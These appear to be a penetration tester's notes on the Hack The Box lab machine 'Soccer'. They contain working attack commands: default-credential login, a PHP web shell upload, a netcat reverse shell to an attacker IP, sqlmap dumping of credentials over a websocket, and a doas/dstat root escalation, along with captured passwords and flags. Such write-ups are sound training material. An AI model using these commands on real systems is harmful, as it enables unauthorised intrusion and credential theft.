# Enumeration
| Property            | Value                                  |
| ------------------- | -------------------------------------- |
| IP                  | 10.10.11.194                           |
| OS                  | Linux 5.4.0-135-generic Ubuntu 20.04.5 |
| Ports               | 22,80,9091                             |
| Domain              |                                        |
| Hostname            | soccer                                 |
| Web server          | nginx 1.18.0                           |
| Web server language | PHP                                    |
| Username            | player                                 |

SSH
- OpenSSH 8.2p1 Ubuntu 4ubuntu0.5

HTTP
- nginx 1.18.0
- Add `10.10.11.194 soccer.htb` to `/etc/hosts`
- It's a football news/club/info site. Might have to use `cewl` for passwords brute-force later.
- `feroxbuster` didn't find any other pages with /dirb/common, but did find something with /dirb/big
	- /tiny -> "H3K Tiny File Manager", written in PHP by "CCP Programmers"
		- Page generates a cookie: "filemanager=q1efomq79ni9f7porlpfpbh24h"
		- Tried admin:admin and admin:password -> should look online for default creds as well -> [documented default creds for nikto](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tiny-file-manager-default-login.yaml) are admin:admin@123 -> they work! 
		- `searchsploit tiny file` finds an exploit for TFM 2.4.6 @ php/webapps/50828.sh
	- /tiny/uploads -> 403 Forbidden
- Response headers don't show much interesting info
- Tiny File Manager continuation after login
	- http://soccer.htb/tiny/tinyfilemanager.php?p= is the redirect after logging in -> server is PHP -> upload PHP web shell? -> uploaded to /tiny/uploads/revy.php
	- Version = Tiny File Manager 2.4.3 -> exploit could be possible
	- Visit http://soccer.htb/tiny/uploads/revy.php -> didn't work, but a simpler PHP shell did work! -> http://soccer.htb/tiny/uploads/revysimple.php?cmd=whoami
	- Netcat reverse shell: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.3 443 >/tmp/f` -> works!

Port 9091
- Also apparently a web server, or "xmltec-xmlmail"
- `nc $ip 9091` -> typing "hello" results in an HTTP 1.1 response
- `feroxbuster --url http://$ip:9091/ --wordlist /usr/share/wordlists/dirb/big.txt --extensions txt,xml` doesn't find anything

Privilege escalation
- Username: player
- OS = Linux 5.4.0-135-generic Ubuntu
- `cat /etc/passwd` users include `player`, `_laurel_`, and `mysql` 
- `cat /etc/nginx.conf`
	- Find 2 includes: /etc/nginx/conf.d/\*.conf and /etc/nginx/sites-enabled/*;
	- Find /etc/nginx/sites-enabled/soc-player.htb, which runs the domain soc-player.soccer.htb on port 80 with a proxy through local port 3000
	- `sudo vim /etc/hosts` to include `10.10.11.194 soc-player.soccer.htb`
- Go to http://soc-player.soccer.htb, sign up, log in, and check out the requests/responses
	- Logging in at /login redirects to /check with HTTP 302
	- Got a free ticket with ticket ID 84535
	- New request cookie `connect.sid` -> it's a `Node` `express` sessions cookie
	- Network tab doesn't show a request when checking the ticket ID
		- Result is just "Ticket exists" or "Ticket doesn't exist"
		- Using Burp shows us the web socket request, but no redirect or anything, which is pretty interesting -> goes to port 9091 on the server
		- Ticket is taken out of the database periodically
		- Signup creates a new ticket, and we interact with the database when checking it
		- Trying `7' OR 1=1 --` didn't work, but `7 OR 1=1 -- ` returns `Ticket Exists`!
		- So there's SQL injection, but there's no output -> try `sqlmap`
			- Target = ws://soc-player.soccer.htb:9091  
			- `sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "1"}' --dbms mysql --level 5 --risk 3 --batch --os Linux` finds Boolean-based blind SQL injection and time-based blind SQL injection -> Boolean seems better for our purposes -> want to dump database users and creds
			- Use `--dbs`, `--tables`, and `--dump` to find `player:PlayerOftheMatch2022`
- Log in as player:PlayerOftheMatch2022 over SSH 

Privilege escalation from `player` to `root`
- Ran the usual commands. `uname -a`, `cat /etc/issue`, `ss -ltn`, `ps auxww`, checked out files in user's home directory, `sudo -l`
- `find / -perm -u=s -type f 2>/dev/null` to find binaries with SUID bit set -> find `/usr/local/bin/doas`
	- [Arch wiki page on doas](https://wiki.archlinux.org/title/Doas) says it works like `sudo`: run commands as another user
	- Googling "doas exploit" finds [this page describing the doas.conf file is vulnerable](https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/doas-privilege-escalation) 
	- `find / -name "*doas*" 2>/dev/null` finds `/usr/local/etc/doas.conf` -> it says "permit nopass player as root cmd /usr/bin/dstat", meaning we can execute `dstat` as `root` without entering a password -> try `doas -u root /usr/bin/dstat` to confirm
	- Check GTFOBins for a `dstat` exploit -> check initial exploit `echo 'import os; os.execv("/bin/sh", ["sh"])' > /usr/local/share/dstat/dstat_xxx.py` -> `doas -u root /usr/bin/dstat --xxx` -> works!

MySQL DB SQL injection
```sql
select * from tickets where id = 7 or 1=1 -- 
select * from tickets where id = 7 or 1=1 -- 
```

```bash
sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "1"}' --dbms mysql --level 5 --risk 3 --batch --os Linux
# --dbs
# -D soccer_db --tables
# -D soccer_db -T accounts --dump
```

Database info
```
Tables
[*] information_schema
[*] mysql
[*] performance_schema
[*] soccer_db
[*] sys

Tables in soccer_db
[*] accounts

Data from soccer_db -> accounts
4 Colums: id, email, username, password
1324  | player@player.htb | PlayerOftheMatch2022 | player
```


Commands
```bash
nmap -T4 -sS -p- $ip
nmap -T4 -sS -p 22,80,9091 -A -oN nmap.txt $ip
feroxbuster --url http://soccer.htb/ --wordlist /usr/share/wordlists/dirb/big.txt --extensions txt,xml,php,html
searchsploit tiny file

# Log in as admin:admin@123 on /tiny and upload revysimple.php to /tiny/uploads

# On target
which nc netcat
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.3 443 >/tmp/f
# On attacker
nc -lvnp 443

# On target
uname -a  # 5.4.0-135-generic #152-Ubuntu
hostname
ss -ltn  # Ports 22, 53, 80, 3306, 3000, 33060, 9091
cat /etc/passwd
cat /etc/nginx.conf
cat /etc/nginx/sites-enabled/soc-player.htb

# Final sqlmap command to retrieve DB info and find user creds
sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "1"}' --dbms mysql --level 5 --risk 3 --batch --os Linux -D soccer_db -T accounts --dump

ssh player@$ip

# GTFOBins dstat exploit
echo 'import os; os.execv("/bin/sh", ["sh"])' > /usr/local/share/dstat/dstat_xxx.py
doas -u root dstat --xxx
```
# Exploitation
```bash
ssh player@$ip
echo 'import os; os.execv("/bin/sh", ["sh"])' > /usr/local/share/dstat/dstat_xxx.py
doas -u root dstat --xxx
```

# Data
Tiny File Manager creds: admin:admin@123

**Users**
`player`
`_laurel`
`mysql`

**Creds**
player:PlayerOftheMatch2022 (email:  player@player.htb)

Signup data
duncan@is.goed - duncan - duncanisgoed
# Flags
user.txt: 6fbac6e69018d137d9fa2f13160d37b2
root.txt: 0633c6ab017f3ee0993fed6ae76b84f9
# Lessons
Misc
- When you find some software, look it up online, e.g., find its GitHub page
- Remember to look for software-specific default credentials when finding an admin panel
- Shell upgrade video by 0xdf: https://www.youtube.com/watch?v=DqE6DxqJg8Q
- TODO: write script that generates simple reverse shell commands that I know about based on my current IP and a given port
- When getting a web shell as `www-data`, you'll need to find a path to regular user privileges
	- Find credentials in database files or by using database access
	- Find other vulnerable services
	- Check web server config and config of other running services
- Finding two database ports open, i.e., 2 running database instances, can imply the existence of 2 web servers
- Command for finding SETUID binaries: `find / -perm -4000 2>/dev/null`
- `sqlmap` over websockets requires `pip install websocket-client`
